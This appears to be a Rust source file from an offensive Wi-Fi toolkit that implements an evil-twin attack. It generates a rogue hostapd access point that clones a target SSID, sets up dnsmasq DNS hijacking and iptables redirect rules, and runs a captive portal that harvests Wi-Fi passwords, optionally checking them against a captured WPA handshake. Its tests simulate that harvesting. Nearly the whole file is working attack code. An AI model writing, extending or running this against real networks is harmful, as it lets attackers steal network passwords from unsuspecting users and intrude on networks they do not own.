//! Evil twin attack: rogue AP + captive portal orchestration.
//!
//! This module is the coordination point for the evil-twin pipeline from
//! `docs/EVIL_TWIN.md`. It is split into two layers:
//!
//! - **Pure configuration generation** ([`hostapd_config`], [`dnsmasq_config`],
//!   [`iptables_rules`]) so the exact files/commands the attack needs can be
//!   unit-tested before any real interface is touched.
//! - A placeholder [`Attack`] state machine that tracks the pipeline phase and
//!   reports progress. Real RF orchestration (spawning `hostapd`, `dnsmasq`,
//!   `iptables`, and the portal server) is driven by the engine in a later
//!   milestone, exactly as the deauth module's injection will be.
//!
//! In verify mode the portal must not start until a WPA handshake is captured;
//! the phase machine watches sniffed frames for the EAPOL exchange (reusing
//! the handshake-capture detector) and only then signals the portal is ready.

use super::Attack;
use super::handshake_capture::HandshakeCapture;
use crate::config::{Config, HandshakeConfig, OnSuccess, PortalConfig, PortalMode};
use crate::core::event::{LogLine, StatusEvent};
use crate::core::service::{ServiceController, TwinRuntime};
use crate::core::wpa::WpaHandshake;
use crate::model::{Frame, Target};
use crate::portal::{AcceptAll, HandshakeVerifier, Hardcoded, Portal, PortalEvent, Verifier};
use std::sync::Arc;
use tokio::net::TcpListener;
use tokio::sync::mpsc;

/// Progress of the evil-twin pipeline.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum TwinPhase {
    /// Verify mode: waiting for a WPA handshake before the portal opens.
    WaitingForHandshake,
    /// Handshake captured (or accept-everything mode) — portal may open.
    PortalReady,
    /// A correct password was submitted.
    Success,
}

/// The evil twin attack state.
pub struct EvilTwin {
    target: Target,
    portal: PortalConfig,
    channel: u8,
    /// Interface hostapd will serve the twin on.
    ap_iface: String,
    /// The twin's gateway / portal address.
    router_ip: String,
    /// Port the captive portal listens on.
    portal_port: u16,
    /// The (throwaway) WPA passphrase the twin advertises.
    passphrase: String,
    phase: TwinPhase,
    ticks: u64,
    /// Handshake capture driving `VerifyHandshake` mode; `None` in
    /// accept-everything mode.
    capture: Option<HandshakeCapture>,
    pending_output: Vec<LogLine>,
}

/// Factory used by the registry. The engine replaces defaults (AP interface,
/// router IP) with values from interface allocation at run time.
pub fn build(target: Target, config: &Config) -> Box<dyn Attack> {
    Box::new(EvilTwin::from_config(target, config, String::new()))
}

impl EvilTwin {
    /// Build an evil twin from a target and config, on the given AP interface.
    ///
    /// Used by both the registry factory and the engine so the two can never
    /// drift apart on channel or passphrase choice.
    pub fn from_config(target: Target, config: &Config, ap_iface: String) -> Self {
        let passphrase = generate_passphrase(&target.id.ssid);
        Self::new(
            target,
            config.portal.clone(),
            config.deauth.fixed_channel.map_or(0, |c| c.0),
            ap_iface,
            "10.0.0.1".into(),
            80,
            passphrase,
        )
    }

    /// Create an evil twin attack.
    #[allow(clippy::too_many_arguments)]
    pub fn new(
        target: Target,
        portal: PortalConfig,
        channel: u8,
        ap_iface: String,
        router_ip: String,
        portal_port: u16,
        passphrase: String,
    ) -> Self {
        let capture = (portal.mode == PortalMode::VerifyHandshake)
            .then(|| HandshakeCapture::new(target.clone(), HandshakeConfig::default()));
        Self {
            target,
            portal,
            channel,
            ap_iface,
            router_ip,
            portal_port,
            passphrase,
            phase: TwinPhase::WaitingForHandshake,
            ticks: 0,
            capture,
            pending_output: Vec::new(),
        }
    }

    /// The current pipeline phase.
    pub fn phase(&self) -> TwinPhase {
        self.phase
    }

    /// The portal configuration governing this twin.
    pub fn portal_config(&self) -> &PortalConfig {
        &self.portal
    }

    /// The AP interface the twin will be served on.
    pub fn ap_iface(&self) -> &str {
        &self.ap_iface
    }

    /// The twin's gateway / portal address.
    pub fn router_ip(&self) -> &str {
        &self.router_ip
    }

    /// The port the captive portal listens on.
    pub fn portal_port(&self) -> u16 {
        self.portal_port
    }

    /// The hostapd configuration for the rogue AP.
    pub fn hostapd_config(&self) -> String {
        format!(
            "interface={iface}\n\
             driver=nl80211\n\
             ssid={ssid}\n\
             hw_mode=g\n\
             channel={channel}\n\
             wmm_enabled=1\n\
             macaddr_acl=0\n\
             auth_algs=1\n\
             ignore_broadcast_ssid=0\n\
             wpa=2\n\
             wpa_passphrase={passphrase}\n\
             wpa_key_mgmt=WPA-PSK\n\
             rsn_pairwise=CCMP\n",
            iface = self.ap_iface,
            ssid = self.target.id.ssid,
            channel = self.channel,
            passphrase = self.passphrase,
        )
    }

    /// The dnsmasq configuration: DHCP and captive-portal DNS hijacking.
    pub fn dnsmasq_config(&self) -> String {
        format!(
            "interface={iface}\n\
             dhcp-range={ip},{ip},12h\n\
             dhcp-option=3,{ip}\n\
             dhcp-option=6,{ip}\n\
             address=/#/{ip}\n\
             no-resolv\n\
             log-dhcp\n",
            iface = self.ap_iface,
            ip = self.router_ip,
        )
    }

    /// The iptables commands that redirect captive clients to the portal.
    ///
    /// Teardown runs the same commands with `-A` replaced by `-D`.
    pub fn iptables_rules(&self) -> Vec<String> {
        vec![
            format!(
                "iptables -t nat -A PREROUTING -i {iface} -p tcp --dport 80 -j DNAT --to-destination {ip}:{port}",
                iface = self.ap_iface,
                ip = self.router_ip,
                port = self.portal_port,
            ),
            format!(
                "iptables -t nat -A POSTROUTING -o {iface} -j MASQUERADE",
                iface = self.ap_iface,
            ),
        ]
    }

    /// The captured handshake, once available (verify mode).
    pub fn handshake(&self) -> Option<&WpaHandshake> {
        self.capture.as_ref().and_then(|c| c.handshake())
    }

    /// Whether the portal may open given the current phase and portal mode.
    pub fn portal_ready(&self) -> bool {
        self.portal.mode == PortalMode::AcceptEverything
            || self.phase != TwinPhase::WaitingForHandshake
    }
}

impl Attack for EvilTwin {
    fn name(&self) -> &str {
        "evil_twin"
    }

    fn channels(&self) -> Vec<u8> {
        vec![self.channel]
    }

    fn on_packet(&mut self, frame: &Frame) -> Vec<Frame> {
        if self.portal.mode == PortalMode::VerifyHandshake
            && self.phase == TwinPhase::WaitingForHandshake
            && let Some(capture) = &mut self.capture
        {
            capture.on_packet(frame);
            self.pending_output.extend(capture.output());
            capture.clear_output();
            if capture.captured() {
                self.phase = TwinPhase::PortalReady;
                self.pending_output.push(LogLine::success(format!(
                    "handshake captured for {} — portal can open",
                    self.target.id.ssid
                )));
            }
        }
        Vec::new()
    }

    fn on_tick(&mut self) -> Vec<Frame> {
        self.ticks += 1;
        if !self.ticks.is_multiple_of(20) {
            return Vec::new();
        }
        self.pending_output.push(match self.phase {
            TwinPhase::WaitingForHandshake => LogLine::info(format!(
                "evil twin: awaiting handshake for {} before portal",
                self.target.id.ssid
            )),
            TwinPhase::PortalReady => LogLine::info("evil twin: portal ready on the twin AP"),
            TwinPhase::Success => LogLine::success(format!(
                "evil twin: correct password captured for {}",
                self.target.id.ssid
            )),
        });
        Vec::new()
    }

    fn output(&self) -> Vec<LogLine> {
        self.pending_output.clone()
    }

    fn clear_output(&mut self) {
        self.pending_output.clear();
    }

    fn cleanup(&mut self) {}
}

/// A deterministic-looking throwaway passphrase for the twin AP.
fn generate_passphrase(seed: &str) -> String {
    format!(
        "wifiraid-{}",
        seed.bytes()
            .fold(0u32, |acc, b| acc.wrapping_mul(31).wrapping_add(b as u32))
    )
}

/// Lifecycle of the evil-twin portal in a run.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum TwinRunState {
    /// No portal yet (verify mode may still be capturing a handshake).
    Idle,
    /// The portal is serving on a bound address.
    Serving {
        /// The bound listener address.
        addr: String,
    },
    /// A correct password was submitted.
    Success,
}

/// The engine-side orchestrator for an evil twin.
///
/// Owns the [`EvilTwin`] attack and drives the captive portal lifecycle:
/// opens the portal once the twin is ready (a handshake in verify mode,
/// immediately in accept-everything mode), forwards every credential as a
/// status event, and requests shutdown after a correct password when the
/// config says to.
///
/// All portal I/O happens here, headlessly — nothing touches a real interface.
pub struct EvilTwinRunner {
    twin: EvilTwin,
    events_tx: mpsc::Sender<PortalEvent>,
    events_rx: mpsc::Receiver<PortalEvent>,
    status_tx: mpsc::Sender<StatusEvent>,
    bind_addr: String,
    state: TwinRunState,
    last_credential: Option<(String, String)>,
    last_success: Option<(String, String)>,
    finished: bool,
    /// Physical service controller (hostapd/dnsmasq/iptables); `None` in
    /// pure-portal (headless) runs.
    services: Option<Arc<dyn ServiceController>>,
    services_up: bool,
}

impl EvilTwinRunner {
    /// Build a runner for `twin`, binding the portal at `bind_addr` and
    /// reporting progress as [`StatusEvent`]s on `status_tx`.
    pub fn new(twin: EvilTwin, bind_addr: String, status_tx: mpsc::Sender<StatusEvent>) -> Self {
        let (events_tx, events_rx) = mpsc::channel(32);
        Self {
            twin,
            events_tx,
            events_rx,
            status_tx,
            bind_addr,
            state: TwinRunState::Idle,
            last_credential: None,
            last_success: None,
            finished: false,
            services: None,
            services_up: false,
        }
    }

    /// Attach a physical service controller so the twin brings up hostapd,
    /// dnsmasq, and iptables alongside the portal.
    pub fn with_services(mut self, services: Arc<dyn ServiceController>) -> Self {
        self.services = Some(services);
        self
    }

    /// The current portal lifecycle state.
    pub fn state(&self) -> &TwinRunState {
        &self.state
    }

    /// The last credential the portal received, if any.
    pub fn last_credential(&self) -> Option<&(String, String)> {
        self.last_credential.as_ref()
    }

    /// The last correct password, if one was submitted.
    pub fn last_success(&self) -> Option<&(String, String)> {
        self.last_success.as_ref()
    }

    /// Whether the run is finished (correct password + shutdown config).
    pub fn is_finished(&self) -> bool {
        self.finished
    }

    /// Feed a sniffed frame into the twin (handshake capture, verify mode).
    pub fn feed_frame(&mut self, frame: &Frame) {
        self.twin.on_packet(frame);
        for line in self.twin.output() {
            let _ = self.status_tx.try_send(StatusEvent::Log { line });
        }
        self.twin.clear_output();
    }

    /// Advance the twin: bring up the AP services and open the portal when
    /// ready, and drain portal events.
    ///
    /// Call on every engine tick; it is cheap when there is nothing to do.
    pub async fn poll(&mut self) {
        if self.state == TwinRunState::Idle && self.twin.portal_ready() && !self.services_up {
            self.bring_up_services();
        }
        if self.state == TwinRunState::Idle && self.twin.portal_ready() {
            self.open_portal().await;
        }
        self.drain_events();
    }

    /// Bring up hostapd + dnsmasq + iptables on the twin's AP interface, if a
    /// controller is attached. Marks the services as up on success so the
    /// portal can open.
    fn bring_up_services(&mut self) {
        let Some(services) = self.services.clone() else {
            self.services_up = true;
            return;
        };
        let runtime = self.runtime();
        match services.start_twin(&runtime) {
            Ok(()) => {
                self.services_up = true;
                let _ = self.status_tx.try_send(StatusEvent::Log {
                    line: LogLine::success(format!(
                        "evil twin services up on {} (hostapd + dnsmasq + iptables)",
                        self.twin.ap_iface()
                    )),
                });
            }
            Err(err) => {
                let _ = self.status_tx.try_send(StatusEvent::Log {
                    line: LogLine::error(format!("evil twin services failed to start: {err}")),
                });
            }
        }
    }

    /// The service runtime derived from the twin's generated configs.
    fn runtime(&self) -> TwinRuntime {
        TwinRuntime {
            hostapd_conf: self.twin.hostapd_config(),
            dnsmasq_conf: self.twin.dnsmasq_config(),
            iptables: self.twin.iptables_rules(),
            iface: self.twin.ap_iface().to_string(),
            router_ip: self.twin.router_ip().to_string(),
        }
    }

    /// Tear down hostapd + dnsmasq + iptables, if they were brought up.
    fn teardown_services(&mut self) {
        if !self.services_up {
            return;
        }
        if let Some(services) = self.services.as_ref() {
            let runtime = self.runtime();
            let _ = services.stop_twin(&runtime);
            let _ = self.status_tx.try_send(StatusEvent::Log {
                line: LogLine::info("evil twin services torn down"),
            });
        }
        self.services_up = false;
    }

    /// Open the captive portal for the twin, if a verifier is available.
    async fn open_portal(&mut self) {
        let Some(verifier) = self.verifier() else {
            return;
        };
        let portal = Portal::new(
            self.twin.target.id.ssid.clone(),
            verifier,
            self.events_tx.clone(),
        );
        match TcpListener::bind(&self.bind_addr).await {
            Ok(listener) => {
                let addr = listener
                    .local_addr()
                    .expect("bound listener has an address");
                tokio::spawn(async move {
                    let _ = portal.serve(listener).await;
                });
                self.state = TwinRunState::Serving {
                    addr: addr.to_string(),
                };
                let _ = self.status_tx.try_send(StatusEvent::Log {
                    line: LogLine::success(format!("evil twin portal up at {addr}")),
                });
            }
            Err(err) => {
                let _ = self.status_tx.try_send(StatusEvent::Log {
                    line: LogLine::error(format!(
                        "evil twin portal failed to bind {}: {err}",
                        self.bind_addr
                    )),
                });
            }
        }
    }

    /// The verifier matching the twin's portal mode, if it can be built yet.
    fn verifier(&self) -> Option<Box<dyn Verifier>> {
        match self.twin.portal_config().mode {
            PortalMode::VerifyHandshake => self
                .twin
                .handshake()
                .cloned()
                .map(|h| Box::new(HandshakeVerifier::new(h)) as Box<dyn Verifier>),
            PortalMode::AcceptEverything => Some(Box::new(AcceptAll)),
            PortalMode::Hardcoded => Some(Box::new(Hardcoded::new(
                self.twin
                    .portal_config()
                    .hardcoded_password
                    .clone()
                    .unwrap_or_default(),
            ))),
        }
    }

    /// Forward every pending portal event as a status event.
    fn drain_events(&mut self) {
        loop {
            match self.events_rx.try_recv() {
                Ok(PortalEvent::Credential { ssid, password }) => {
                    self.last_credential = Some((ssid.clone(), password.clone()));
                    let _ = self.status_tx.try_send(StatusEvent::Log {
                        line: LogLine::warning(format!(
                            "evil twin credential for {ssid}: {password}"
                        )),
                    });
                }
                Ok(PortalEvent::Success { ssid, password }) => {
                    self.last_success = Some((ssid.clone(), password));
                    self.state = TwinRunState::Success;
                    let _ = self.status_tx.try_send(StatusEvent::Log {
                        line: LogLine::success(format!(
                            "evil twin captured correct password for {ssid}"
                        )),
                    });
                    if self.twin.portal_config().on_success == OnSuccess::Shutdown {
                        self.finished = true;
                    }
                }
                Err(mpsc::error::TryRecvError::Empty | mpsc::error::TryRecvError::Disconnected) => {
                    break;
                }
            }
        }
    }
}

impl Drop for EvilTwinRunner {
    fn drop(&mut self) {
        self.teardown_services();
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::core::wpa::tests::test_helpers;
    use crate::model::{Channel, MacAddress};

    fn target() -> Target {
        Target::new("HomeWiFi", Channel(6), "A2:DB:22:AF:08:A0".parse().unwrap())
    }

    fn twin() -> EvilTwin {
        EvilTwin::new(
            target(),
            PortalConfig::default(),
            6,
            "wlan0".into(),
            "10.0.0.1".into(),
            80,
            "hunter2pass".into(),
        )
    }

    #[test]
    fn hostapd_config_contains_twin_identity() {
        let config = twin().hostapd_config();
        assert!(config.contains("interface=wlan0"));
        assert!(config.contains("ssid=HomeWiFi"));
        assert!(config.contains("channel=6"));
        assert!(config.contains("wpa_passphrase=hunter2pass"));
        assert!(config.contains("rsn_pairwise=CCMP"));
    }

    #[test]
    fn dnsmasq_config_redirects_dns_to_router() {
        let config = twin().dnsmasq_config();
        assert!(config.contains("interface=wlan0"));
        assert!(config.contains("dhcp-range=10.0.0.1,10.0.0.1,12h"));
        assert!(config.contains("address=/#/10.0.0.1"));
        assert!(config.contains("no-resolv"));
    }

    #[test]
    fn iptables_rules_redirect_http_to_portal() {
        let rules = twin().iptables_rules();
        assert_eq!(rules.len(), 2);
        assert!(rules[0].contains("PREROUTING"));
        assert!(rules[0].contains("--dport 80"));
        assert!(rules[0].contains("--to-destination 10.0.0.1:80"));
        assert!(rules[1].contains("MASQUERADE"));
    }

    #[test]
    fn verify_mode_gates_portal_on_handshake() {
        let mut twin = EvilTwin::new(
            target(),
            PortalConfig {
                mode: PortalMode::VerifyHandshake,
                ..PortalConfig::default()
            },
            6,
            "wlan0".into(),
            "10.0.0.1".into(),
            80,
            "x".into(),
        );
        assert!(!twin.portal_ready());
        assert!(twin.handshake().is_none());

        // A real M1 + M2 exchange unlocks the portal with a verifiable handshake.
        let ap = target().bssid;
        let client: MacAddress = "AA:BB:CC:DD:EE:FF".parse().unwrap();
        let anonce = [0x11u8; 32];
        let snonce = [0x22u8; 32];
        twin.on_packet(&test_helpers::m1_frame(ap, client, anonce));
        assert!(!twin.portal_ready());
        let (m2_frame, _) =
            test_helpers::m2_frame(ap, client, "HomeWiFi", "S3cret-Pass!", anonce, snonce);
        twin.on_packet(&m2_frame);
        assert!(twin.portal_ready());
        assert_eq!(twin.phase(), TwinPhase::PortalReady);
        let handshake = twin.handshake().expect("handshake stored");
        assert!(handshake.verify("S3cret-Pass!"));
        assert!(!handshake.verify("nope"));
    }

    #[test]
    fn accept_everything_is_immediately_ready() {
        let twin = EvilTwin::new(
            target(),
            PortalConfig {
                mode: PortalMode::AcceptEverything,
                ..PortalConfig::default()
            },
            6,
            "wlan0".into(),
            "10.0.0.1".into(),
            80,
            "x".into(),
        );
        assert!(twin.portal_ready());
    }

    #[test]
    fn passphrase_is_deterministic_per_ssid() {
        assert_eq!(
            generate_passphrase("HomeWiFi"),
            generate_passphrase("HomeWiFi")
        );
        assert_ne!(
            generate_passphrase("HomeWiFi"),
            generate_passphrase("OtherNet")
        );
    }

    /// Raw HTTP exchange over a TCP socket, returning the response body.
    async fn http(addr: &str, request: &str) -> String {
        use std::time::Duration;
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        use tokio::net::TcpStream;

        let mut stream = TcpStream::connect(addr).await.unwrap();
        stream.write_all(request.as_bytes()).await.unwrap();
        let mut response = String::new();
        let mut buf = [0u8; 2048];
        loop {
            match tokio::time::timeout(Duration::from_secs(2), stream.read(&mut buf)).await {
                Ok(Ok(0)) => break,
                Ok(Ok(n)) => response.push_str(&String::from_utf8_lossy(&buf[..n])),
                Ok(Err(err)) => panic!("portal read error: {err}"),
                Err(_) => panic!("portal read timed out"),
            }
        }
        response
    }

    fn body(response: &str) -> &str {
        response.split("\r\n\r\n").nth(1).unwrap_or_default()
    }

    async fn post(addr: &str, password: &str) -> String {
        let payload = format!("password={password}");
        http(
            addr,
            &format!(
                "POST /submit HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{payload}",
                payload.len()
            ),
        )
        .await
    }

    fn runner(mode: PortalMode) -> (EvilTwinRunner, mpsc::Receiver<StatusEvent>) {
        let (status_tx, status_rx) = mpsc::channel(64);
        let twin = EvilTwin::from_config(
            target(),
            &Config {
                portal: PortalConfig {
                    mode,
                    ..PortalConfig::default()
                },
                ..Config::default()
            },
            "wlan0".into(),
        );
        (
            EvilTwinRunner::new(twin, "127.0.0.1:0".into(), status_tx),
            status_rx,
        )
    }

    fn serving_addr(runner: &EvilTwinRunner) -> String {
        match runner.state() {
            TwinRunState::Serving { addr } => addr.clone(),
            other => panic!("expected portal serving, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn accept_everything_opens_portal_immediately_and_harvests() {
        let (mut runner, _status_rx) = runner(PortalMode::AcceptEverything);
        runner.poll().await;
        let addr = serving_addr(&runner);

        let response = post(&addr, "letmein").await;
        assert!(body(&response).contains("Connected"));

        runner.poll().await;
        assert_eq!(
            runner.last_success(),
            Some(&("HomeWiFi".to_string(), "letmein".to_string()))
        );
        assert!(runner.is_finished());
    }

    #[tokio::test]
    async fn verify_mode_opens_portal_only_after_handshake_and_accepts_real_password() {
        let (mut runner, _status_rx) = runner(PortalMode::VerifyHandshake);
        // No handshake yet: portal stays down.
        runner.poll().await;
        assert_eq!(runner.state(), &TwinRunState::Idle);

        // Feed a real M1 + M2 exchange with a known password.
        let ap = target().bssid;
        let client: MacAddress = "AA:BB:CC:DD:EE:FF".parse().unwrap();
        let anonce = [0x11u8; 32];
        let snonce = [0x22u8; 32];
        runner.feed_frame(&test_helpers::m1_frame(ap, client, anonce));
        let (m2_frame, _) =
            test_helpers::m2_frame(ap, client, "HomeWiFi", "S3cret-Pass!", anonce, snonce);
        runner.feed_frame(&m2_frame);

        runner.poll().await;
        let addr = serving_addr(&runner);

        let wrong = post(&addr, "not-it").await;
        assert!(body(&wrong).contains("Wrong password"));
        runner.poll().await;
        assert!(runner.last_success().is_none());

        let right = post(&addr, "S3cret-Pass!").await;
        assert!(body(&right).contains("Connected"));
        runner.poll().await;
        assert_eq!(
            runner.last_success(),
            Some(&("HomeWiFi".to_string(), "S3cret-Pass!".to_string()))
        );
        assert!(runner.is_finished());
    }

    #[tokio::test]
    async fn keep_harvesting_does_not_finish_after_success() {
        let (mut runner, _status_rx) = runner(PortalMode::AcceptEverything);
        runner.poll().await;
        let addr = serving_addr(&runner);

        // Override to keep harvesting after the first success.
        runner.twin.portal = PortalConfig {
            mode: PortalMode::AcceptEverything,
            on_success: OnSuccess::KeepHarvesting,
            ..PortalConfig::default()
        };

        let _ = post(&addr, "hunter2").await;
        runner.poll().await;
        assert!(runner.last_success().is_some());
        assert!(!runner.is_finished());
    }

    #[tokio::test]
    async fn runner_brings_up_and_tears_down_services() {
        use crate::core::service::test_support::MockController;

        let services = Arc::new(MockController::default());
        let (status_tx, _status_rx) = mpsc::channel(64);
        let twin = EvilTwin::from_config(
            target(),
            &Config {
                portal: PortalConfig {
                    mode: PortalMode::AcceptEverything,
                    ..PortalConfig::default()
                },
                ..Config::default()
            },
            "wlan0".into(),
        );
        let runner = EvilTwinRunner::new(twin, "127.0.0.1:0".into(), status_tx)
            .with_services(services.clone());
        let mut runner = runner;

        runner.poll().await;
        assert_eq!(services.started.lock().unwrap().len(), 1);
        assert!(runner.services_up);
        let started = services.started.lock().unwrap()[0].clone();
        assert_eq!(started.iface, "wlan0");
        assert_eq!(started.router_ip, "10.0.0.1");
        assert!(started.hostapd_conf.contains("ssid=HomeWiFi"));

        drop(runner);
        assert_eq!(services.stopped.lock().unwrap().len(), 1);
    }
}
